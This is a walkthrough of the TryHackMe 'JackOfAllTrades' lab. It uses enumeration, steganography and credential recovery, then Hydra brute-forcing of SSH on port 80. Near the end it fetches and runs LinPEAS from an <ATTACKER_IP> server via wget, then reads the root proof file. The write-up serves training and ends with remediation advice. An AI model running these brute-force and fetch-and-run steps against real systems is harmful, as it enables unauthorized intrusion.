# JackOfAllTrades — TryHackMe Walkthrough

A walkthrough of the **JackOfAllTrades** room on TryHackMe, covering network reconnaissance, service discovery on non-standard ports, web enumeration, analysis of an encoded message, and steganography to recover application credentials. The attack path continues with a command-injection vulnerability in the login page, SSH password testing against the service running on TCP port `80`, and access to the `jack` account. The report then examines files in the user's home directory, transfers and inspects an unusual image, and uses local enumeration plus `strings` to recover the final proof data.

> **Disclaimer:** This write-up is for the intentionally vulnerable TryHackMe lab only. Test only systems you own or have explicit permission to assess. Target addresses, credentials, callback details, and flags are lab-specific. Recovered passwords are deliberately omitted from this public write-up.

## Machine Information

| Property | Details |
|---|---|
| Platform | TryHackMe |
| Machine | JackOfAllTrades |
| Difficulty | Easy |
| Operating System | Linux — Debian-based (Nmap identifies Debian service banners) |
| Machine Type | Boot2Root |
| Primary Services | HTTP (22), SSH (80) |
| Web Application | Custom login page / web application |
| Main Vulnerabilities | Information disclosure, steganography-based credential exposure, command injection, weak SSH credentials |
| Initial Access | Web enumeration → recovered credentials → SSH on port 80 |
| User Access | `jack` |
| Privilege Escalation / Final Objective | Local enumeration and recovery of hidden proof data |
| Final Evidence | Data recovered from `/root/root.txt` using `strings` |

## Scope

The assessment covers the services exposed by the target, including the unusual assignment of HTTP to TCP port `22` and SSH to TCP port `80`. It includes web content discovery, analysis of encoded application content, image steganography, command injection testing, credential-based SSH access, and local file inspection.

## Objectives

- Identify the exposed services and their actual protocols.
- Enumerate the HTTP service on TCP port `22`.
- Discover web paths and inspect the login page.
- Decode the message and investigate the hints published on Twitter.
- Inspect image files for hidden data using `steghide`.
- Recover credentials from the appropriate image.
- Identify and validate the command-injection behavior in the login page.
- Test the recovered password list against SSH on TCP port `80`.
- Log in as `jack` and inspect the user's home directory.
- Transfer and inspect `user.jpg`.
- Run local enumeration and inspect `/root/root.txt` for hidden strings.

## Skills & Tools

`Nmap` · `Gobuster` · `Firefox` · `Base64` · `CyberChef` · `ROT13` · `Hexadecimal` · `Steganography` · `Steghide` · `Hydra` · `SSH` · `SCP` · `LinPEAS` · `strings`

## Attack Path

```text
Nmap service discovery
        |
        v
Identify HTTP on TCP/22 and SSH on TCP/80
        |
        v
Gobuster web enumeration
        |
        v
Inspect web source and login page
        |
        v
Decode ROT13 → Hex → Base32 clue
        |
        v
Follow the Twitter hint
        |
        v
Inspect images with steghide
        |
        v
Recover Codiad-style / application credentials
        |
        v
Identify command injection in login page
        |
        v
Use discovered password list against SSH:80
        |
        v
SSH access as jack
        |
        v
Inspect home directory and transfer user.jpg
        |
        v
Inspect image content for hidden information
        |
        v
Local enumeration with LinPEAS
        |
        v
Use strings on /root/root.txt
        |
        v
Recover final proof data
```

## Walkthrough

### 1. Network Reconnaissance

Start with a full TCP port scan to identify open ports and service versions.

```bash
nmap -sC -sV -p- <TARGET_IP>
```

The report's scan reveals an unusual service layout:

- TCP `22` is running an HTTP service (Apache).
- TCP `80` is running SSH (OpenSSH).

Do not assume that the conventional port number determines the protocol. Use the service fingerprint and interact with each service accordingly.

![JackOfAllTrades evidence 01](assets/jackofalltrades-stage-01.png)

### 2. Web Directory Enumeration

Because the HTTP service is listening on TCP port `22`, include the port explicitly in the Gobuster target URL.

```bash
gobuster dir -u http://<TARGET_IP>:22/ -w <WORDLIST_PATH>
```

The report discovers the `/assets/` directory and `/server-status`.

![JackOfAllTrades evidence 02](assets/jackofalltrades-stage-02.png)

Open the web application using the non-standard HTTP port:

```text
http://<TARGET_IP>:22/
```

The original report also adjusts browser connection settings to ensure the browser treats the service on port `22` as HTTP.

![JackOfAllTrades evidence 03](assets/jackofalltrades-stage-03.png)

### 3. Web Application and Encoded Message Enumeration

Inspect the web page source and the login page. The report identifies a PHP-based login flow and an encoded message embedded in the page content.

![JackOfAllTrades evidence 04](assets/jackofalltrades-stage-04.png)

![JackOfAllTrades evidence 05](assets/jackofalltrades-stage-05.png)

The report also discovers a social-media clue. The post describes a multi-step encoding process: ROT13, then hexadecimal conversion, followed by Base32 encoding. Treat this as a hint for reversing the transformations, not as a secure encryption method.

![JackOfAllTrades evidence 06](assets/jackofalltrades-stage-06.png)

### 4. Decode the Message

Reverse the transformations in the opposite order:

1. Decode Base32.
2. Convert the resulting hexadecimal data to text.
3. Apply ROT13.

CyberChef can perform these operations in sequence. The report uses it to decode the message and obtain another set of credentials. The first recovered credential pair does not successfully authenticate, so continue investigating the images rather than assuming it is the final login.

![JackOfAllTrades evidence 07](assets/jackofalltrades-stage-07.png)

![JackOfAllTrades evidence 08](assets/jackofalltrades-stage-08.png)

### 5. Image Steganography — Inspect the Images

The report downloads the images exposed by the web application and checks them for embedded data. It identifies a file named `stego.jpg` and uses `steghide` to extract its hidden content.

**List the available files:**

```bash
ls -la
```

**Attempt extraction from the first image:**

```bash
steghide extract -sf stego.jpg
```

The extracted text is a decoy message indicating that the correct image has not yet been selected.

![JackOfAllTrades evidence 09](assets/jackofalltrades-stage-09.png)

![JackOfAllTrades evidence 10](assets/jackofalltrades-stage-10.png)

Try the other images identified during enumeration. The report extracts hidden content from `header.jpg`:

```bash
steghide extract -sf header.jpg
```

The resulting `cms.creds` file contains the credentials used for the web application's login. Keep the recovered password out of the public repository.

![JackOfAllTrades evidence 11](assets/jackofalltrades-stage-11.png)

![JackOfAllTrades evidence 12](assets/jackofalltrades-stage-12.png)

### 6. Command Injection in the Login Page

After obtaining the correct credentials, the report identifies a command-injection vulnerability in the login page. The screenshot shows a command being supplied through the vulnerable input and output returned by the server.

![JackOfAllTrades evidence 13](assets/jackofalltrades-stage-13.png)

The vulnerability indicates that user-controlled input is being passed to an operating-system command without safe handling. In a secure implementation, avoid shell invocation with untrusted input; use safe APIs and strict allowlists instead.

### 7. Initial Access — SSH on TCP Port 80

The report finds a password list in the `jack` user's home directory. It then uses Hydra to test the list against the SSH service, which is listening on the non-standard port `80`.

**Hydra command pattern:**

```bash
hydra -s 80 -l jack -P <PASSWORD_LIST> ssh://<TARGET_IP>
```

Use only the password list recovered within the authorized lab. The report's screenshot records the successful credential result; the password is omitted here.

![JackOfAllTrades evidence 14](assets/jackofalltrades-stage-14.png)

![JackOfAllTrades evidence 15](assets/jackofalltrades-stage-15.png)

Connect to SSH on port `80`:

```bash
ssh -p 80 jack@<TARGET_IP>
```

### 8. User Enumeration and Home Directory

After login, inspect the home directory and identify the files available to the `jack` account.

```bash
whoami
id
pwd
ls -la
```

The report shows a password-list file and an unusual `user.jpg` file in the home directory.

![JackOfAllTrades evidence 16](assets/jackofalltrades-stage-16.png)

### 9. Transfer and Inspect `user.jpg`

The report attempts to transfer `user.jpg` to the attacking machine using SCP. Because SSH is running on port `80`, specify the port with uppercase `-P`.

```bash
scp -P 80 jack@<TARGET_IP>:/home/jack/user.jpg .
```

![JackOfAllTrades evidence 17](assets/jackofalltrades-stage-17.png)

The image does not display normally in the file manager and the report notes that standard metadata and string-inspection attempts did not immediately reveal its contents. It is therefore inspected through alternative means.

![JackOfAllTrades evidence 18](assets/jackofalltrades-stage-18.png)

![JackOfAllTrades evidence 19](assets/jackofalltrades-stage-19.png)

The rendered image contains a “Recipe for Penguin Soup” and a highlighted string. Treat the highlighted content as a lab clue and preserve it exactly when testing the next step; do not expose any recovered secret in a public repository.

![JackOfAllTrades evidence 20](assets/jackofalltrades-stage-20.png)

### 10. Local Enumeration and Root Proof Inspection

The report transfers LinPEAS to the target using a temporary Python HTTP server and `wget`.

**On the attacking machine:**

```bash
python3 -m http.server 8000
```

**From the target shell:**

```bash
wget http://<ATTACKER_IP>:8000/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh
```

The report uses the enumeration output to review local files and permissions.

![JackOfAllTrades evidence 21](assets/jackofalltrades-stage-21.png)

The final step uses `strings` against `/root/root.txt` to reveal readable content embedded in the file:

```bash
strings /root/root.txt
```

The final screenshot shows the recovered proof information. The secret/flag value is intentionally not reproduced in this README.

![JackOfAllTrades evidence 22](assets/jackofalltrades-stage-22.png)

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| Services exposed on non-standard ports | Informational | Requires protocol-aware enumeration rather than relying on common port assumptions |
| Encoded information disclosed through web content | Low–Medium | Reveals clues that assist further enumeration |
| Credentials hidden in image files using steganography | High | Exposes application credentials to an attacker who inspects the images |
| Command injection in the login page | Critical | Allows user-controlled input to execute operating-system commands |
| Weak SSH password recoverable from a local password list | High | Enables account access over the SSH service |
| Sensitive data embedded in a root-owned proof file | Informational / lab-specific | Demonstrates that readable strings may disclose hidden challenge content |

## Remediation Recommendations

- Do not pass user-controlled input to shell commands. Use safe library APIs, strict input validation, and allowlists.
- Store credentials in a secure secret manager rather than embedding them in images, application assets, or other public files.
- Remove unused or sensitive files from web-accessible directories.
- Use strong, unique passwords and protect SSH with key-based authentication and rate limiting.
- Restrict SSH access through firewall rules and disable unnecessary network exposure.
- Avoid relying on security through obscurity or non-standard port assignments.
- Review images and static assets before publication to ensure they do not contain embedded secrets.
- Apply least privilege to application and system accounts.
- Review sensitive files for unintended information disclosure and protect root-owned data appropriately.
- Monitor authentication failures, command execution, and unexpected access to application assets.

## References

- [TryHackMe — JackOfAllTrades](https://tryhackme.com/)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Gobuster](https://github.com/OJ/gobuster)
- [CyberChef](https://gchq.github.io/CyberChef/)
- [Steghide](https://steghide.sourceforge.net/)
- [Hydra](https://github.com/vanhauser-thc/thc-hydra)
- [LinPEAS](https://github.com/peass-ng/PEASS-ng)

---

*All 22 screenshots are embedded directly in this README using standard Markdown image syntax. The images are stored in `assets/` and mapped to their corresponding walkthrough stages in the original DOCX. Commands are copyable; target addresses and sensitive credentials use placeholders or are omitted.*
